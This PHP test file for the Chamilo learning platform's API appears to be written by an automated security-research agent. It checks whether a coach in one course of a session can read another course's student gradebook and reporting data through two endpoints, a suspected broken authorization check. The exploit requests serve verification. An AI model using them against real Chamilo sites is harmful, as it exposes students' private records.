<?php

declare(strict_types=1);

/* For licensing terms, see /license.txt */

namespace Chamilo\Tests\CoreBundle\Api;

use Chamilo\CoreBundle\Entity\Course;
use Chamilo\CoreBundle\Entity\GradebookCategory;
use Chamilo\CoreBundle\Entity\Session;
use Chamilo\CoreBundle\Entity\User;
use Chamilo\CoreBundle\Repository\Node\CourseRepository;
use Chamilo\CoreBundle\Repository\SessionRepository;
use Chamilo\CoreBundle\Settings\SettingsManager;
use Chamilo\Tests\AbstractApiTest;
use Chamilo\Tests\ChamiloTestTrait;

/**
 * Agent138 verification of TOP hypothesis from agent130:
 * Session S with courses A+B; attacker COURSE_COACH in A only.
 * Combo1: attacker1 (coach A only, not enrolled in B) GET tracking for victim in B
 *         with sessionId=S. Gate uses hasCoachInCourseList (any course) instead of
 *         hasCourseCoachInCourse(target) -> vulnerable if 200 + marker min=138.0.
 * Combo2: attacker2 (coach A + student in B/S) GET course-reporting/learner-detail
 *         cid=B&sid=S&userId=V -> vulnerable if 200 + victim username in body.
 * Controls: legit coach-in-B tracking 200+marker; attacker1 without sessionId 403;
 *           HR unmanaged tracking 403; student-only (no coach) reporting 403.
 * Vulnerable combos are recorded (not asserted) so CI log carries booleans either way;
 * controls ARE asserted.
 */
final class Agent138ChamiloTopVerifyTest extends AbstractApiTest
{
    use ChamiloTestTrait;

    private const string TRACKING_URI = '/api/tracking/user_gradebook_result_in_course_and_session';
    private const string REPORTING_URI = '/api/course-reporting/learner-detail';
    private const int MARKER_MIN = 138;

    public function testAgent138TopVerify(): void
    {
        self::getContainer()->get(SettingsManager::class)
            ->updateSetting('course.block_registered_users_access_to_open_course_contents', 'false')
        ;

        /** @var CourseRepository $courseRepo */
        $courseRepo = self::getContainer()->get(CourseRepository::class);

        $courseA = $this->createCourse('Agent138 Course A');
        $courseA->setVisibility(Course::OPEN_PLATFORM);
        $courseB = $this->createCourse('Agent138 Course B');
        $courseB->setVisibility(Course::OPEN_PLATFORM);

        $victim = $this->createUser('a138_victim');
        $attacker1 = $this->createUser('a138_attacker1');
        $attacker2 = $this->createUser('a138_attacker2');
        $legitCoachB = $this->createUser('a138_coachb');
        $studentOnly = $this->createUser('a138_studentonly');
        $hr = $this->createUser('a138_hr', '', '', 'ROLE_HR');

        $courseB->addUserAsStudent($victim);
        $courseRepo->update($courseA);
        $courseRepo->update($courseB);

        $session = $this->createSession('Agent138 Session SB');
        $session->addCourse($courseA);
        $session->addCourse($courseB);
        $session->addUserInCourse(Session::COURSE_COACH, $attacker1, $courseA);
        $session->addUserInCourse(Session::COURSE_COACH, $attacker2, $courseA);
        $session->addUserInCourse(Session::COURSE_COACH, $legitCoachB, $courseB);
        $session->addUserInCourse(Session::STUDENT, $victim, $courseB);
        $session->addUserInCourse(Session::STUDENT, $attacker2, $courseB);
        $session->addUserInCourse(Session::STUDENT, $studentOnly, $courseB);
        $session->addUserInSession(Session::STUDENT, $victim);
        $session->addUserInSession(Session::STUDENT, $attacker2);
        $session->addUserInSession(Session::STUDENT, $studentOnly);
        self::getContainer()->get(SessionRepository::class)->update($session);

        // Distinctive gradebook marker: certif_min_score=138 returned as float "min"
        // by getUserGradebookGlobal even with no evaluations.
        $em = $this->getEntityManager();
        $category = (new GradebookCategory())
            ->setTitle('ZZMARKER138')
            ->setCourse($courseB)
            ->setSession($session)
            ->setUser($this->getUser('admin'))
            ->setWeight(100)
            ->setVisible(true)
            ->setLocked(0)
            ->setCertifMinScore(self::MARKER_MIN)
        ;
        $em->persist($category);
        $em->flush();

        $sid = (int) $session->getId();
        $bid = (int) $courseB->getId();
        $vid = (int) $victim->getId();

        $results = [];

        // Combo1 (hypothesis): coach-in-A only, B OPEN_PLATFORM, with sessionId
        $results['combo1_tracking'] = $this->doGet(
            $attacker1,
            self::TRACKING_URI.'?userId='.$vid.'&courseId='.$bid.'&sessionId='.$sid
        );

        // Control: same attacker, no sessionId -> expect 403
        $results['control_no_session'] = $this->doGet(
            $attacker1,
            self::TRACKING_URI.'?userId='.$vid.'&courseId='.$bid
        );

        // Control: legit coach-in-B, with sessionId -> expect 200 + marker
        $results['control_legit_coach_b'] = $this->doGet(
            $legitCoachB,
            self::TRACKING_URI.'?userId='.$vid.'&courseId='.$bid.'&sessionId='.$sid
        );

        // Control: HR unmanaged -> expect 403
        $results['control_hr_unmanaged'] = $this->doGet(
            $hr,
            self::TRACKING_URI.'?userId='.$vid.'&courseId='.$bid.'&sessionId='.$sid
        );

        // Combo2 (hypothesis): coach-in-A + student-in-B/S, reporting learner-detail
        $results['combo2_reporting'] = $this->doGet(
            $attacker2,
            self::REPORTING_URI.'?cid='.$bid.'&sid='.$sid.'&userId='.$vid
        );

        // Control: student in B/S only, no coach anywhere, reporting -> expect 403
        $results['control_studentonly_reporting'] = $this->doGet(
            $studentOnly,
            self::REPORTING_URI.'?cid='.$bid.'&sid='.$sid.'&userId='.$vid
        );

        // Extra record: attacker1 (coach A only, not student B) reporting -> expect 403 at listener
        $results['combo1_reporting'] = $this->doGet(
            $attacker1,
            self::REPORTING_URI.'?cid='.$bid.'&sid='.$sid.'&userId='.$vid
        );

        foreach ($results as $k => $r) {
            fwrite(STDERR, \sprintf(
                "AGENT138_RESULT %s status=%d marker_min138=%s victim_in_body=%s body_snippet=%s\n",
                $k,
                $r['status'],
                $r['marker'] ? 'true' : 'false',
                $r['victim'] ? 'true' : 'false',
                substr(str_replace(["\n", "\r"], ' ', $r['body']), 0, 300)
            ));
        }
        fwrite(STDERR, 'AGENT138_JSON='.json_encode($results)."\n");
        fwrite(STDERR, \sprintf(
            "AGENT138_IDS sessionId=%d courseB=%d victimId=%d\n",
            $sid,
            $bid,
            $vid
        ));

        // Controls must hold (asserted):
        $this->assertSame(200, $results['control_legit_coach_b']['status'], 'legit coach-in-B must be 200');
        $this->assertTrue($results['control_legit_coach_b']['marker'], 'legit coach-in-B body must contain marker min=138.0');
        $this->assertSame(403, $results['control_no_session']['status'], 'attacker1 without sessionId must be 403');
        $this->assertSame(403, $results['control_hr_unmanaged']['status'], 'HR unmanaged must be 403');
        $this->assertSame(403, $results['control_studentonly_reporting']['status'], 'student-only reporting must be 403');

        // Vulnerable combos: recorded above, only sanity-range asserted here.
        $this->assertContains($results['combo1_tracking']['status'], [200, 403], 'combo1 status unexpected');
        $this->assertContains($results['combo2_reporting']['status'], [200, 403], 'combo2 status unexpected');
    }

    /**
     * @return array{status:int, marker:bool, victim:bool, body:string}
     */
    private function doGet(User $user, string $uri): array
    {
        $response = $this->createClientWithCredentials($this->getUserTokenFromUser($user))->request('GET', $uri);
        $status = $response->getStatusCode();
        try {
            $body = $response->getContent();
        } catch (\Throwable $e) {
            // ApiPlatform test Response::getContent() throws on 4xx; body not needed for 403s.
            $body = $e->getMessage();
        }
        fwrite(STDERR, \sprintf("AGENT138_STEP uri=%s status=%d body_snippet=%s\n", $uri, $status, substr(str_replace(["\n", "\r"], ' ', $body), 0, 300)));
        $decoded = json_decode($body, true);
        $marker = \is_array($decoded) && isset($decoded['min']) && (float) $decoded['min'] === (float) self::MARKER_MIN;
        if (!$marker && str_contains($body, '138.0')) {
            $marker = true;
        }

        return [
            'status' => $response->getStatusCode(),
            'marker' => $marker,
            'victim' => str_contains($body, 'a138_victim'),
            'body' => $body,
        ];
    }
}
